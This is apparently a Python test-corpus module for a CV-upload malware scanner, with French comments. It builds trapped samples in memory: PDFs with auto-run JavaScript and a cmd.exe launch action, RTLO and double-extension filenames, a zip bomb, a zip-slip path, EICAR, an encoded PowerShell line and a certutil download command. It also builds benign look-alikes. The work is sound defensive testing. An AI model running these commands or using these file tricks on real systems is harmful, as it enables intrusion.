"""Corpus étiqueté pour mesurer la précision du moteur.

Deux familles de fichiers, fabriqués EN MÉMOIRE (rien n'est écrit sur le disque) :

- « piégés » (étiquette 1) : reproduisent la forme des attaques par fichier qu'une plateforme
  de dépôt de CV reçoit réellement (PDF piégés, fichiers déguisés, archives dangereuses,
  noms trompeurs, commandes d'attaque, fichier de test antivirus EICAR...). Ils restent
  inoffensifs : aucun vrai programme, JavaScript qui n'affiche qu'un message.
- « sains » (étiquette 0) : des fichiers qu'un candidat envoie normalement (PDF, Word,
  Excel, images, textes, archives), y compris des cas LIMITES volontairement difficiles
  (PDF qui s'ouvre sur une page précise, formulaire PDF avec calculs JavaScript, CV d'un
  administrateur système qui cite des commandes) : c'est là que se trouvent les fausses alertes.

On peut ajouter un dossier réel de fichiers sains (ex. ses propres documents) avec
« evaluer --sains DOSSIER ».

Les mots-clés sont assemblés en morceaux pour que ce fichier source ne soit pas
lui-même signalé quand on analyse le code du projet.
"""

from __future__ import annotations

import io
import random
import zipfile
import zlib
from dataclasses import dataclass

from .samples import MARQUEUR_SIG02, _archive_connue_bin

PIEGE, SAIN = 1, 0

# --- morceaux de syntaxe PDF ------------------------------------------------
P = b"%" + b"PDF-1."
JS = b"/Java" + b"Script"
JSC = b"/J" + b"S"
OA = b"/Open" + b"Action"
AA = b"/A" + b"A"
LANCER = b"/Lau" + b"nch"
FICHIER_JOINT = b"/Embedded" + b"File"
FORM = b"/Acro" + b"Form"
FIN = b"%" + b"%EOF\n"
RTLO = "‮"


@dataclass
class Echantillon:
    nom: str
    contenu: bytes
    etiquette: int          # 1 = piégé, 0 = sain
    categorie: str
    description: str


def _pdf(corps: bytes, version: bytes = b"4") -> bytes:
    return P + version + b"\n" + corps + b"\n" + FIN


def _texte_pdf(texte: str) -> bytes:
    flux = b"BT /F1 12 Tf 72 720 Td (" + texte.encode("latin-1", "replace") + b") Tj ET"
    return (b"1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n"
            b"3 0 obj<</Type/Page/Parent 2 0 R/Contents 4 0 R>>endobj\n"
            b"4 0 obj<</Length " + str(len(flux)).encode() + b">>stream\n" + flux + b"\nendstream endobj")


def _zip(membres, chiffre: bool = False) -> bytes:
    t = io.BytesIO()
    with zipfile.ZipFile(t, "w", zipfile.ZIP_DEFLATED) as z:
        for nom, data in membres:
            z.writestr(nom, data)
    data = bytearray(t.getvalue())
    if chiffre:                       # bit « chiffré » dans les en-têtes (aucun vrai chiffrement nécessaire)
        for sig, dec in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
            pos = 0
            while (pos := data.find(sig, pos)) != -1:
                data[pos + dec] |= 1
                pos += 4
    return bytes(data)


def _ooxml(dossier: str, texte: str) -> bytes:
    return _zip([("[Content_Types].xml", b"<?xml version='1.0'?><Types/>"),
                 ("_rels/.rels", b"<Relationships/>"),
                 (f"{dossier}/document.xml", f"<doc><p>{texte}</p></doc>".encode())])


def _eicar() -> bytes:
    """Fichier de test antivirus standard, construit en mémoire uniquement."""
    return b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + b"EICAR-STANDARD-" + b"ANTIVIRUS-TEST-FILE!$H+H*"


def _png(rng: random.Random) -> bytes:
    pixels = bytes(rng.randrange(40) for _ in range(3000))
    return b"\x89PNG\r\n\x1a\n" + b"\x00\x00\x00\rIHDR" + bytes(17) + zlib.compress(pixels)


def _jpg(rng: random.Random) -> bytes:
    return b"\xff\xd8\xff\xe0\x00\x10JFIF\x00" + bytes(rng.randrange(60) for _ in range(2500)) + b"\xff\xd9"


def corpus_pieges() -> list[Echantillon]:
    alerte = b"(app.alert('test CVault'))"
    pdfs = {
        "ouverture_js": _pdf(b"1 0 obj<</Type/Catalog" + OA + b" 2 0 R>>endobj\n2 0 obj<</S" + JS + JSC + alerte + b">>endobj"),
        "action_page_js": _pdf(b"1 0 obj<</Type/Page" + AA + b"<</O 2 0 R>>>>endobj\n2 0 obj<</S" + JS + JSC + alerte + b">>endobj"),
        "lancement_programme": _pdf(b"1 0 obj<</Type/Catalog" + OA + b"<</S" + LANCER + b"/F(cmd.exe)>>>>endobj"),
        "js_flux_compresse": _pdf(b"1 0 obj<</Type/Catalog" + OA + b" 2 0 R>>endobj\n2 0 obj<</Filter/FlateDecode>>stream\n"
                                  + zlib.compress(b"<</S" + JS + JSC + alerte + b">>") + b"\nendstream endobj", b"5"),
        "masque_hex": _pdf(b"1 0 obj<</Type/Catalog" + OA + b" 2 0 R>>endobj\n2 0 obj<</S/J#61va" + b"Script" + JSC + alerte + b">>endobj"),
        "masque_hex_total": _pdf(b"1 0 obj<</Type/Catalog/Open#41ction 2 0 R>>endobj\n2 0 obj<</S/#4a#61#76#61" + b"Script"
                                 + JSC + alerte + b">>endobj"),
        "fichier_joint_auto": _pdf(b"1 0 obj<</Type/Catalog" + OA + b" 2 0 R>>endobj\n2 0 obj<</S" + JS + JSC
                                   + b"(this.exportDataObject({cName:'cv.txt'}))>>endobj\n3 0 obj<</Type" + FICHIER_JOINT + b">>endobj"),
    }
    out = [Echantillon(f"cv_{k}.pdf", v, PIEGE, "pdf", f"PDF piégé : {k.replace('_', ' ')}") for k, v in pdfs.items()]
    piege = pdfs["ouverture_js"]
    texte = "Curriculum vitae".encode()
    out += [
        Echantillon("photo.jpg", piege, PIEGE, "deguise", "PDF piégé renommé en image"),
        Echantillon("lettre.docx", pdfs["masque_hex"], PIEGE, "deguise", "PDF piégé renommé en document Word"),
        Echantillon("releve.png", pdfs["lancement_programme"], PIEGE, "deguise", "PDF qui lance un programme, renommé en image"),
        Echantillon("cv.pdf.exe", texte + b" 1", PIEGE, "nom", "double extension .pdf.exe"),
        Echantillon("diplome.docx.scr", texte + b" 2", PIEGE, "nom", "double extension .docx.scr"),
        Echantillon("photo.jpg.js", texte + b" 3", PIEGE, "nom", "double extension .jpg.js"),
        Echantillon(f"cv{RTLO}fdp.exe", texte + b" 4", PIEGE, "nom", "caractère RTLO (s'affiche cvexe.pdf)"),
        Echantillon(f"lettre{RTLO}xcod.scr", texte + b" 5", PIEGE, "nom", "caractère RTLO (s'affiche lettrercs.docx)"),
        Echantillon("dossier.zip", _zip([("lisez-moi.txt", b"ok"), ("pieces/facture.txt", MARQUEUR_SIG02)]), PIEGE,
                    "archive", "motif connu dans un sous-dossier de l'archive"),
        Echantillon("candidature.zip", _zip([("cv.pdf", piege)]), PIEGE, "archive", "PDF piégé dans une archive"),
        Echantillon("imbriquee.zip", _zip([("niveau2.zip", _zip([("niveau3.zip", _zip([("cv.pdf", piege)]))]))]), PIEGE,
                    "archive", "PDF piégé dans 3 archives imbriquées"),
        Echantillon("bombe.zip", _zip([("zeros.bin", bytes(40 * 1024 * 1024))]), PIEGE, "archive", "bombe ZIP"),
        Echantillon("slip.zip", _zip([("../../Windows/System32/x.txt", b"x")]), PIEGE, "archive", "chemin ../ (zip slip)"),
        Echantillon("protege.zip", _zip([("cv.pdf", piege)], chiffre=True), PIEGE, "archive",
                    "archive chiffrée (contenu impossible à analyser)"),
        Echantillon("eicar.com", _eicar(), PIEGE, "signature", "fichier de test antivirus EICAR (en mémoire)"),
        Echantillon("eicar_dans.zip", _zip([("eicar.com", _eicar())]), PIEGE, "signature", "EICAR dans une archive"),
        Echantillon("archive.bin", _archive_connue_bin(), PIEGE, "signature", "empreinte de la liste connue (SIG-01)"),
        Echantillon("facture.txt", b"Facture\n" + MARQUEUR_SIG02 + b"\n", PIEGE, "signature", "motif connu (SIG-02)"),
        Echantillon("notes.txt", b"lancer : power" + b"shell -enc SQBFAFgA\n", PIEGE, "commande", "PowerShell encodé"),
        Echantillon("install.txt", b"cert" + b"util -urlcache -f http://exemple.invalid/a.exe a.exe\n", PIEGE, "commande",
                    "téléchargement par certutil"),
    ]
    return out


def corpus_sains(graine: int = 24) -> list[Echantillon]:
    rng = random.Random(graine)
    prenoms = ["Sara", "Youssef", "Imane", "Omar", "Salma", "Mehdi", "Nora", "Hamza", "Lina", "Karim"]
    out = []
    for i, p in enumerate(prenoms):
        out.append(Echantillon(f"cv_{p.lower()}.pdf", _pdf(_texte_pdf(f"CV de {p} - experience {i + 1} ans")), SAIN,
                               "pdf", "CV en PDF"))
        out.append(Echantillon(f"cv_{p.lower()}.docx", _ooxml("word", f"CV de {p}"), SAIN, "office", "CV Word"))
        out.append(Echantillon(f"lettre_{p.lower()}.txt", f"Madame, Monsieur, je suis {p}.\n".encode() * 8, SAIN,
                               "texte", "lettre de motivation"))
    out += [
        Echantillon(f"photo_{i}.png", _png(rng), SAIN, "image", "photo d'identité PNG") for i in range(4)
    ] + [
        Echantillon(f"photo_{i}.jpg", _jpg(rng), SAIN, "image", "photo d'identité JPEG") for i in range(4)
    ] + [
        Echantillon("notes.xlsx", _ooxml("xl", "Moyenne 15,2"), SAIN, "office", "relevé de notes Excel"),
        Echantillon("presentation.pptx", _ooxml("ppt", "Projet de fin d'etudes"), SAIN, "office", "présentation"),
        Echantillon("diplomes.zip", _zip([("licence.pdf", _pdf(_texte_pdf("Licence"))),
                                          ("bac.pdf", _pdf(_texte_pdf("Baccalaureat")))]), SAIN, "archive",
                    "archive de diplômes"),
        Echantillon("portfolio.zip", _zip([(f"img{i}.png", _png(rng)) for i in range(3)]), SAIN, "archive",
                    "archive d'images"),
        Echantillon("references.csv", b"nom;entreprise;telephone\n" + b"Ali;ACME;0600000000\n" * 20, SAIN, "texte",
                    "tableau CSV"),
        Echantillon("profil.json", b'{"nom": "Sara", "competences": ["Python", "SQL"]}', SAIN, "texte", "JSON"),
        Echantillon("compresse.bin", bytes(rng.randrange(256) for _ in range(8192)), SAIN, "divers",
                    "données compressées (entropie élevée)"),
        # --- cas limites : légitimes mais proches d'une attaque -------------
        Echantillon("cv_ouverture_page2.pdf", _pdf(b"1 0 obj<</Type/Catalog" + OA + b"[3 0 R/Fit]>>endobj\n"
                                                   + _texte_pdf("CV")), SAIN, "limite",
                    "PDF qui s'ouvre sur une page précise (OpenAction sans script)"),
        Echantillon("formulaire_candidature.pdf", _pdf(b"1 0 obj<</Type/Catalog" + FORM + b" 5 0 R>>endobj\n"
                                                       b"5 0 obj<</Fields[]/CO[6 0 R]>>endobj\n6 0 obj<</S" + JS + JSC
                                                       + b"(event.value = this.getField('a').value * 2)>>endobj"),
                    SAIN, "limite", "formulaire PDF avec un calcul JavaScript (pas d'ouverture automatique)"),
        Echantillon("cv_admin_systeme.txt", "Compétences : scripts Windows (".encode() + b"cmd" + b".exe /c"
                    + ", PowerShell), Active Directory.".encode(), SAIN, "limite",
                    "CV d'administrateur système qui cite des commandes"),
        Echantillon("archive_vide.zip", _zip([]), SAIN, "limite", "archive vide"),
    ]
    return out


def corpus_complet() -> list[Echantillon]:
    return corpus_pieges() + corpus_sains()
